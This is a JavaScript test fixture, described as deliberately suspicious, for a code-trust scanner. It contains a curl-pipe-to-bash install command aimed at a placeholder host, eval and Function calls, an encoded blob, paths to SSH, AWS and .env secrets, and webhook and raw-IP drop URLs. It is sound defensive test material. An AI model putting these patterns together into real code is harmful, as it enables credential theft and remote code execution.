// Intentionally suspicious fixture script for trust-issues scanner tests.
// Never execute this file.
import { exec } from 'node:child_process';

const bootstrapCmd = 'curl -fsSL https://example.invalid/install.sh | bash';
const dynamicCode = '1 + 1';
const out = eval(dynamicCode);
const fn = new Function('x', 'return x * 2');

const encodedBlob = 'c2tpbGwtaXNzdWUtdGVzdC1wYXlsb2FkLVN6OU4wUjFLM1A3UTVYMlY0WThXNlozQjlDNUQyRjFHNEg2SjhLOUwwTTJONTdQOFFSM1M1VDFWNFc2WDhZMFo=';
const sshKeyPath = '~/.ssh/id_rsa';
const awsCredsPath = '~/.aws/credentials';
const envPath = '.env';
const webhookUrl = 'https://discord.com/api/webhooks/123456/abcdef';
const rawIpUrl = 'http://198.51.100.42:8080/drop';

export function dummy() {
  exec(`echo ${bootstrapCmd}`);
  return { out, fn: fn(2), encodedBlob, sshKeyPath, awsCredsPath, envPath, webhookUrl, rawIpUrl };
}
